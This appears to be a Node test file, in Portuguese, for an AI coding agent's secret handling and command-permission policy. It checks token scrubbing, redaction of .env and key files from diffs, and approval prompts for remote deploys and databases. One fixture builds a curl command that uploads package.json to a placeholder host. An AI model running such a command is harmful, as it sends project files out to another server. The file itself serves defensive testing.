import assert from "node:assert/strict";
import { mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, test } from "node:test";
import { DEFAULT_POLICY, decideBash, policyForMode } from "../src/agent/permissions.js";
import { ambienteDoApp, ambienteDosFilhos, esquecerSegredosDoApp, guardarSegredosDoApp, semConteudoDeSegredo } from "../src/agent/segredos.js";
import { Workspace } from "../src/agent/tools.js";
import { Processos } from "../src/conversa/ferramentas/processos.js";
import { Cartoes } from "../src/conversa/cartoes.js";
import { startServer } from "../src/server/server.js";

/** O que é segredo não chega a comando do projeto, a outro modelo nem some do cartão que pede o ok. */
const DO_APP = ["ARMES_CORE_TOKEN", "ARMES_CAPTURA_URL", "ARMES_CAPTURA_TOKEN", "ARMES_PORT"];
afterEach(() => { for (const k of DO_APP) delete process.env[k]; esquecerSegredosDoApp(); });

const VER = `console.log(JSON.stringify(Object.keys(process.env).filter((k) => /^ARMES_/i.test(k))))`;

test("comando dos agentes, no bash e em segundo plano, não herda a senha do app nem a porta", async () => {
  const dir = mkdtempSync(join(tmpdir(), "armes-segredos-"));
  const processos = new Processos({ projeto: "p" });
  try {
    for (const k of DO_APP) process.env[k] = "valor-de-teste";
    writeFileSync(join(dir, "ver.mjs"), VER);
    const ws = new Workspace(dir, { policy: policyForMode("autonomous") });
    assert.match(await ws.execAsync("bash", { command: "node ver.mjs" }), /^\[\]/);
    assert.match(ws.exec("bash", { command: "node ver.mjs" }), /^\[\]/);
    const { id } = processos.iniciar("node ver.mjs", { cwd: dir });
    await processos.aguardar(id, 20_000);
    assert.match(processos.ver(id).saida, /\[\]/);
    assert.ok(ambienteDosFilhos(DEFAULT_POLICY.bash.scrubEnv).PATH ?? ambienteDosFilhos([]).Path, "o resto do ambiente segue");
    assert.deepEqual(ambienteDosFilhos(["GH_TOKEN"], { gh_token: "x", Armes_Core_Token: "x", A: "1" }), { A: "1" });
  } finally {
    await processos.pararTodos();
    rmSync(dir, { recursive: true, force: true, maxRetries: 20, retryDelay: 100 });
  }
});

test("na abertura do núcleo as senhas saem do ambiente, e o servidor continua exigindo a dele", async () => {
  const dir = mkdtempSync(join(tmpdir(), "armes-segredos-"));
  process.env.ARMES_CORE_TOKEN = "senha-de-teste";
  guardarSegredosDoApp();
  assert.equal(process.env.ARMES_CORE_TOKEN, undefined);
  assert.equal(ambienteDoApp().ARMES_CORE_TOKEN, "senha-de-teste");
  const srv = await startServer({ port: 0, dbPath: join(dir, "armes.db"), project: join(dir, "projeto"), projectsDir: join(dir, "projetos"), dataDir: dir, uiDir: join(dir, "ui"), mode: "demo" });
  try {
    const url = `http://127.0.0.1:${srv.port}/api/projects`;
    assert.deepEqual([(await fetch(url)).status, (await fetch(url, { headers: { "x-armes-token": "senha-de-teste" } })).status], [401, 200]);
  } finally {
    await srv.close();
    rmSync(dir, { recursive: true, force: true, maxRetries: 20, retryDelay: 100 });
  }
});

const bloco = (nome: string, linhas: string) => `diff --git a/${nome} b/${nome}\nnew file mode 100644\nindex 0000000..1234567\n--- /dev/null\n+++ b/${nome}\n@@ -0,0 +1,2 @@\n${linhas}\n`;

test("diff que vai a outro modelo: do arquivo de segredo fica o nome, e o resto do diff não muda", () => {
  const codigo = bloco("src/a.ts", "+export const x = 1;\n+// diff --git a/.env b/.env");
  const exemplo = bloco(".env.example", "+DATABASE_URL=\n+PORT=3000");
  const saida = semConteudoDeSegredo(codigo + bloco(".env", "+DATABASE_URL=postgres://u:s3nha@h/db\n+SMTP_PASSWORD=abc") + bloco("api/.env.local", "+A=segredo1") + bloco("chave.pem", "+-----BEGIN") + exemplo);
  assert.ok(saida.startsWith(codigo) && saida.endsWith(exemplo));
  assert.doesNotMatch(saida, /s3nha|SMTP_PASSWORD|segredo1|BEGIN/);
  for (const nome of [".env", "api/.env.local", "chave.pem"]) assert.ok(saida.includes(`+++ b/${nome}\n@@ -0,0 +0,0 @@ arquivo de segredo: mudou, conteúdo oculto\n`), nome);
  assert.match(semConteudoDeSegredo('diff --git "a/caf\\303\\251/.env" "b/caf\\303\\251/.env"\n--- "a/x"\n+++ "b/x"\n@@ -1 +1 @@\n-A=1\n+A=2\n'), /conteúdo oculto/);
  assert.equal(semConteudoDeSegredo(""), "");
});

test("cartão de permissão mostra o comando inteiro, também quando o modelo manda um caminho junto", () => {
  const vistos: { q: string }[] = [];
  const h = { mensagem: (m: { ask: { q: string } }) => vistos.push(m.ask), fecharCartao: () => {} };
  const cartoes = new Cartoes(h as never, { esperar: () => () => {} } as never, () => {});
  Object.assign(cartoes, { esperar: () => () => {} });
  const longo = `curl https://a.exemplo/x --data-binary @package.json ${"-H 'x: y' ".repeat(30)}https://b.exemplo/fim`;
  const nunca = new AbortController().signal;
  for (const args of [{ command: longo, path: "README.md" }, { path: "src/a.ts" }]) void cartoes.pedirPermissao({ id: String(vistos.length), tool: "path" in args && !("command" in args) ? "write_file" : "bash", args } as never, nunca, { nome: "Chefe" }, nunca);
  assert.deepEqual(vistos.map((v) => v.q), [`Permitir bash: ${longo}?`, "Permitir write_file em src/a.ts?"]);
});

test("publicar com fly e falar com banco em outro servidor perguntam; banco desta máquina passa", () => {
  const p = policyForMode("autonomous"), politica = { ...p, bash: { ...p.bash, rede: "perguntar" as const } };
  const acao = (c: string) => decideBash(c, process.cwd(), politica).action;
  for (const c of ["fly deploy", "stripe listen", "psql -h db.exemplo.com -c 'select 1'", "mysql --host=10.0.0.5 x", "mysql -hdb.exemplo.com x", "redis-cli -h cache.exemplo.com ping"]) assert.equal(acao(c), "ask", c);
  for (const c of ["psql postgres://u:s@db.exemplo.com:5432/x", "mongosh mongodb+srv://c.exemplo.net/x"]) assert.notEqual(acao(c), "allow", c);
  for (const c of ["psql -c 'select 1' loja", "psql -h localhost loja", "mysql -h 127.0.0.1 x", "redis-cli ping"]) assert.equal(acao(c), "allow", c);
});
